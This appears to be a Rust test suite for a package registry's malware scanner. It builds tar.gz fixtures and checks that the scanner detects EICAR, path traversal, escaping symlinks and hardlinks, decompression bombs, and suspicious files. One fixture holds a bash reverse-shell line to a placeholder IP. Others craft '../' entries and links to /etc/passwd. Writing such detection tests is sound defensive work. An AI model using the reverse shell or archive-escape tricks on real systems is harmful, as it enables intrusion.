use flate2::{write::GzEncoder, Compression};
use pkgd_registry_server::scanner::{scan_package, MAX_ENTRY_BYTES};
use std::io::Write;
use tar::{Builder, EntryType, Header};

fn build_tar_gz(entries: Vec<(&str, &[u8])>) -> Vec<u8> {
    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    {
        let mut tar = Builder::new(&mut gz);
        for (path, content) in entries {
            let mut header = Header::new_gnu();
            header.set_size(content.len() as u64);
            header.set_mode(0o644);
            header.set_cksum();
            tar.append_data(&mut header, path, content).unwrap();
        }
        tar.finish().unwrap();
    }
    gz.finish().unwrap()
}

fn build_tar_gz_with_link(path: &str, entry_type: EntryType, target: &str) -> Vec<u8> {
    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    {
        let mut tar = Builder::new(&mut gz);
        let mut header = Header::new_gnu();
        header.set_entry_type(entry_type);
        header.set_size(0);
        header.set_mode(0o777);
        tar.append_link(&mut header, path, target).unwrap();
        tar.finish().unwrap();
    }
    gz.finish().unwrap()
}

#[test]
fn test_scanner_clean_archive() {
    let archive = build_tar_gz(vec![
        ("README.md", b"# Hello World\n"),
        ("bin/tool", b"#!/bin/sh\necho ok\n"),
    ]);
    let res = scan_package(&archive);
    assert!(res.is_clean, "Expected clean scan, got: {:?}", res.threats);
    assert!(res.threats.is_empty());
}

#[test]
fn test_scanner_detects_eicar() {
    let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    let archive = build_tar_gz(vec![("payload.txt", eicar)]);
    let res = scan_package(&archive);
    assert!(!res.is_clean);
    assert!(res.threats.iter().any(|t| t.contains("EICAR")));
}

#[test]
fn test_scanner_detects_path_traversal() {
    // Construct a raw tar header with ".." manually because tar::Builder::append_data rejects ".."
    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    {
        let mut header = Header::new_gnu();
        let path_bytes = b"../escape.sh";
        header.as_gnu_mut().unwrap().name[..path_bytes.len()].copy_from_slice(path_bytes);
        let data = b"echo pwned";
        header.set_size(data.len() as u64);
        header.set_mode(0o755);
        header.set_cksum();
        gz.write_all(header.as_bytes()).unwrap();
        gz.write_all(data).unwrap();
        let pad = 512 - (data.len() % 512);
        gz.write_all(&vec![0u8; pad]).unwrap();
        gz.write_all(&[0u8; 1024]).unwrap();
    }
    let archive = gz.finish().unwrap();
    let res = scan_package(&archive);
    assert!(!res.is_clean);
    assert!(
        res.threats
            .iter()
            .any(|t| t.to_lowercase().contains("malware") && t.contains("Path traversal")),
        "Expected path traversal malware threat, got: {:?}",
        res.threats
    );
}

#[test]
fn test_scanner_detects_unsafe_symlink_and_hardlink() {
    let abs_symlink = build_tar_gz_with_link("bin/evil", EntryType::Symlink, "/etc/passwd");
    let res = scan_package(&abs_symlink);
    assert!(!res.is_clean);
    assert!(
        res.threats
            .iter()
            .any(|t| t.to_lowercase().contains("malware") && t.contains("symlink")),
        "Expected unsafe symlink threat, got: {:?}",
        res.threats
    );

    let escaping_symlink = build_tar_gz_with_link("a/link", EntryType::Symlink, "../../outside");
    let res2 = scan_package(&escaping_symlink);
    assert!(!res2.is_clean);
    assert!(res2.threats.iter().any(|t| t.contains("symlink")));

    let escaping_hardlink = build_tar_gz_with_link("a/hard", EntryType::Link, "../outside");
    let res3 = scan_package(&escaping_hardlink);
    assert!(!res3.is_clean);
    assert!(res3.threats.iter().any(|t| t.contains("hardlink")));

    // Safe intra-archive symlink should pass
    let safe_symlink = build_tar_gz_with_link("bin/sub/link", EntryType::Symlink, "../target");
    let res4 = scan_package(&safe_symlink);
    assert!(
        res4.is_clean,
        "Expected safe intra-archive symlink to pass, got: {:?}",
        res4.threats
    );
}

#[test]
fn test_scanner_blocks_decompression_bomb() {
    // 17 MiB of zeros compresses to ~17 KiB of gzip, exceeding MAX_ENTRY_BYTES (16 MiB)
    let bomb_size = (MAX_ENTRY_BYTES as usize) + (1024 * 1024);
    let zeros = vec![0u8; bomb_size];
    let archive = build_tar_gz(vec![("bomb.bin", &zeros)]);
    assert!(
        archive.len() < 100_000,
        "Compressed bomb should be small, got {} bytes",
        archive.len()
    );

    let res = scan_package(&archive);
    assert!(!res.is_clean);
    assert!(
        res.threats
            .iter()
            .any(|t| t.to_lowercase().contains("malware") && t.contains("Decompression bomb")),
        "Expected decompression bomb threat, got: {:?}",
        res.threats
    );
}

#[test]
fn test_scanner_detects_suspicious_patterns_and_extensions() {
    let archive = build_tar_gz(vec![
        ("helper.exe", b"MZ"),
        ("install.sh", b"/bin/bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"),
    ]);
    let res = scan_package(&archive);
    assert!(!res.is_clean);
    assert!(res.threats.iter().any(|t| t.contains("Suspicious file extension")));
    assert!(res.threats.iter().any(|t| t.contains("Reverse Shell pattern")));
}

#[test]
fn test_scanner_handles_corrupt_archive() {
    let res = scan_package(b"not a valid gzip tarball");
    assert!(!res.is_clean);
}
